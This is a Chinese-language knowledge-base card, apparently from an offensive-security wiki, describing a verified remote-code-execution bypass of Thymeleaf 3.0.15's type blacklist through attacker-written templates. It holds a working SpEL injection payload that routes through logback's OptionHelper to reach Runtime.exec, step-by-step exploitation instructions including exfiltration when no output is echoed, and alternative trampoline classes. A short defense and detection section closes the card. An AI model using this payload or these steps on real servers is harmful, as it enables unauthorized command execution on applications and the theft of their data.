---
id: web-java-expression-spel-thymeleaf-3015-acl-blacklist-optionhelper-bypass
title: Thymeleaf 3.0.15 模板文件可写内联表达式 RCE：java 类名 12 黑名单与 OptionHelper 跳板绕过
type: scenario
domain: web
path: web/java/expression/spel
technique: thymeleaf-3015-acl-blacklist-trampoline-bypass
tags:
- java
- thymeleaf
- spel
- ssti
- sandbox-bypass
- blacklist
- rce
- template
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: Thymeleaf 3.0.15.RELEASE
verification:
  verified_by: V1178
  verified_at: '2026-12-13T18:06:54+08:00'
  notes: 已对照原文与全部14张图片核对 containsExpression视图名拦截 12类黑名单 isTypeAllowed实现 OptionHelper跳板payload与执行回显均一致 按原文明确版本设置Thymeleaf 3.0.15.RELEASE 与3.1.2前缀黑名单卡版本实现不同 --force理由成立 卡片无source字段
url: /docs/web/java/expression/spel/web-java-expression-spel-thymeleaf-3015-acl-blacklist-optionhelper-bypass/
draft: false
kb_aliases:
- Thymeleaf 3.0.15 黑名单绕过
- ThymeleafEvaluationContextACLTypeLocator
- ExpressionUtils.isTypeAllowed
- BLACKLISTED_CLASS_NAME_PREFIXES
- OptionHelper instantiateByClassName
- SpelExpressionParser 跳板
- 模板文件写入 SSTI
- 内联表达式 [[${...}]]
---

## 一句话结论

当攻击者能改写、上传或创建模板文件时，可在模板中写入内联表达式 `[[${...}]]` 绕开 Thymeleaf 3.0.15 针对视图名/URL 的 `containsExpression` 检测；求值时 `ThymeleafEvaluationContextACLTypeLocator.findType` 会用 `ExpressionUtils.isTypeAllowed` 拦截 12 个固定 java 类名（Runtime、Thread、Class、ClassLoader 等，且只检查以 `java` 开头的全限定名），但未被列入黑名单的 `ch.qos.logback.core.util.OptionHelper` 可经 `instantiateByClassName` 反射实例化 `SpelExpressionParser`，由其独立解析的字符串不再经过该 ACL，最终执行 `T(java.lang.Runtime).getRuntime().exec(...)` 命令。

## 原理

- 第一道防线（3.0.15 的补丁）：`SpringRequestUtils.containsExpression` 线性扫描字符串，遇到 `$ * # @ ~` 后紧跟 `{` 即判定存在表达式；`checkViewNameNotInRequest` 对视图名、原始 requestURI 和请求参数都做该检查，命中即抛 `View name contains an expression...`。因此 URL path、返回值、fragment 等视图名注入在 3.0.15 下会被直接拦截（需要 `$${}` 双写等绕过）。
- 模板文件可写时第一道防线失效：该检查只覆盖视图名与请求参数，模板文件内容中的 `[[...]]` 是 Thymeleaf 合法的内联表达式语法，写入后随模板渲染直接进入表达式求值流程。
- 第二道防线（类型 ACL）：`ThymeleafEvaluationContextACLTypeLocator` 在构造时执行 `this.typeLocator.removeImport("java.lang")`（使 `T(Runtime)` 这类简写无法解析）；`findType(typeName)` 先调用 `ExpressionUtils.isTypeAllowed(typeName)`：取第一个 `.` 之前的包名，仅当包名为 `java` 时，遍历 `BLACKLISTED_CLASS_NAME_PREFIXES`（共 12 项：`java.lang.Runtime`、`java.lang.Thread`、`java.lang.Class`、`java.lang.ClassLoader`、`java.lang.reflect.Executable`、`java.sql.DriverManager`、`java.util.concurrent.Future`、`java.util.concurrent.FutureTask`、`java.util.concurrent.RunnableFuture`、`java.util.concurrent.Executor`、`java.util.concurrent.ListenableFuture`、`java.lang.Runnable`）做 `startsWith` 匹配，命中返回 false 并抛 `Access is forbidden for type ...`。非 `java` 包的类型引用一律放行。
- 为什么能绕过：黑名单只检查表达式语法树中 `T(...)`/`new` 书写的类型名。`T(ch.qos.logback.core.util.OptionHelper)` 属 `ch` 包，直接放行；`OptionHelper.instantiateByClassName("org.springframework.expression.spel.standard.SpelExpressionParser", "".getClass().getSuperclass(), T(ch.qos.logback.core.util.OptionHelper).getClassLoader())` 把危险类名当普通字符串传入并反射实例化出 SpEL 解析器；随后 `parseExpression("T(java.lang.String).forName('java.lang.Runtime')...")` 由这个独立解析器解析执行，完全不再经过 Thymeleaf 的 TypeLocator，`java.lang.Runtime` 在 Thymeleaf 表达式里被禁，但在内层字符串里可用。`T(java.lang.String)` 本身虽是 java 包但不在 12 个前缀内，也会放行。
- 为什么用 `forName` 而不是直接写 `T(java.lang.Runtime)`：后者作为 Thymeleaf 表达式的 TypeReference 会被 `isTypeAllowed` 拦截；把它藏进内层字符串后不再受检。
- 利用面：logback-core 是 Spring Boot 默认依赖，`OptionHelper` 是公开的反射实例化工具，因此常见环境都具备该跳板。

## 触发条件

- 目标使用 Thymeleaf 3.0.15.RELEASE（thymeleaf-spring5 3.0.15）。
- 攻击者能改写/上传/创建被渲染的模板文件：模板编辑、上传覆盖模板目录、任意文件写、主题/邮件模板等。
- 模板允许内联表达式（HTML 模式默认支持 `[[${...}]]`），且目标对该模板有渲染入口。
- classpath 含 logback-core（Spring Boot 默认）；模板目录未做签名校验或只读保护。

## 利用步骤

1. 确认版本：报错栈或 jar 名出现 `thymeleaf-spring5-3.0.15.RELEASE`；对 URL/viewname 直接投递 `__${...}__` 会被 `containsExpression` 拦截，说明补丁在位、需走模板写入路线。
2. 定位模板写入点：模板上传、在线编辑、主题上传、任意文件写；目标路径为应用加载的 `templates/` 目录或已知模板名。
3. 在模板中写入内联表达式 payload（见 PoC），也可写在会被解析的 `th:*` 属性中。
4. 访问渲染该模板的页面，触发 SpEL 求值；页面会回显 `Process[pid=..., exitValue="not exited"]` 一类结果并执行命令。
5. 无回显时改用写文件、`#response.getWriter().print(...)` 或 DNS/HTTP 外带；若目标无 logback，换用其它允许包中可反射实例化表达式解析器的跳板类（见关联卡）。

## PoC

```text
[[${T(ch.qos.logback.core.util.OptionHelper).instantiateByClassName("org.springframework.expression.spel.standard.SpelExpressionParser","".getClass().getSuperclass(),T(ch.qos.logback.core.util.OptionHelper).getClassLoader()).parseExpression("T(java.lang.String).forName('java.lang.Runtime').getRuntime().exec('calc')").getValue()}]]
```

实测环境：Thymeleaf 3.0.15.RELEASE + Spring 5.3.27，模板 `welcome.html` 写入该行后访问页面，弹计算器且响应体返回 `Process[pid=6416, exitValue="not exited"]`。直接写 `[[${T(java.lang.Runtime).getRuntime().exec("calc")}]]` 会被 ACL 拦截并报 `Access is forbidden for type 'java.lang.Runtime' ... Blacklisted classes are: [...]`。

## 变体与关联

- 关联：[[web-java-expression-spel-thymeleaf-312-istypeallowed-prefix-blacklist-bypass]]（Thymeleaf 3.1.2 的包名前缀黑名单 + 同类跳板；本卡是 3.0.15 的固定 12 类黑名单实现，版本与防护逻辑不同）。
- 关联：[[web-java-expression-spel-jwt-leak-upload-thymeleaf-template-rce]]（上传/写模板触发 Thymeleaf 渲染的入口链）。
- 关联：[[web-java-expression-spel-ruoyi-thymeleaf-fragment-ssti]]（`containsExpression` 检查与 `$${}` 双写绕过；本卡说明模板文件写入为何能绕开同一检查）。
- 变体：模板写入方式可换上传覆盖、路径穿越、主题编辑、日志/错误模板覆盖等；跳板类可换 Jackson `ClassUtil.createInstance`、Hikari `UtilityElf.createInstance` 等。
- 边界：模板目录只读或写入有签名/完整性校验时不可用；内联表达式被禁用或模板引擎启用更严格白名单时失效；`removeImport("java.lang")` 使 `T(Runtime)` 简写不可用，需全限定名或字符串反射。

## 检测与防御

- 模板目录对 Web 进程只读，禁止用户可控内容写入；必须支持模板编辑/上传时做签名校验与白名单。
- 升级 Thymeleaf 至修复该黑名单绕过逻辑的版本；最小化 classpath（无必要时移除 logback 以外的反射实例化入口）。
- 检测：模板内容或请求中出现 `[[${`、`OptionHelper`、`instantiateByClassName`、`SpelExpressionParser`、`parseExpression`、`java.lang.Runtime` 等组合字符串；异常栈出现 `ThymeleafEvaluationContextACLTypeLocator.findType`、`ExpressionUtils.isTypeAllowed`、`Access is forbidden for type`。
- 响应：定位被写入的模板文件与写入入口（上传/编辑/文件写），清除恶意模板并修复入口，排查同类模板写入点。
